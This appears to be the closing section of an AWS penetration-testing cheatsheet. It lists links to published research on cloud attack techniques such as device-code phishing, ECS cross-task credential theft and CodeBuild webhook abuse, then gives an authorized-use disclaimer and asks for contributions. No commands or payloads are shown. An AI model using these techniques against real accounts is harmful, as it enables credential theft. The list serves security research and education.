- Device-code phishing against IAM Identity Center: https://blog.christophetd.fr/phishing-for-aws-credentials-via-aws-sso-device-code-authentication/
- `aws login --remote` phishing: https://www.mitiga.io/blog/inside-aws-login-exploring-a-new-phishing-method
- whoAMI — AMI name confusion: https://securitylabs.datadoghq.com/articles/whoami-a-cloud-image-name-confusion-attack/
- ECScape — cross-task credential theft on ECS (EC2): https://www.sweet.security/blog/ecscape-understanding-iam-privilege-boundaries-in-amazon-ecs
- CodeBreach — unanchored CodeBuild webhook filters: https://www.wiz.io/blog/wiz-research-codebreach-vulnerability-aws-codebuild
- Bedrock AgentCore code interpreter role exposure: https://sonraisecurity.com/blog/sandboxed-to-compromised-new-research-exposes-credential-exfiltration-paths-in-aws-code-interpreters/
- Exploring `sts:AssumeRoot`: https://www.elastic.co/security-labs/exploring-aws-sts-assumeroot

---

*Compiled for authorized security testing and education. All sample output is fictional and redacted. Verify every command against current AWS documentation before use — AWS APIs, CLI options, and tool syntax change frequently.*

> Found a sharp command that belongs here? Don’t let it sit in your terminal history collecting dust — open a pull request and help make this cheatsheet more dangerous to bad configs and more useful to good operators. 🦊⚡
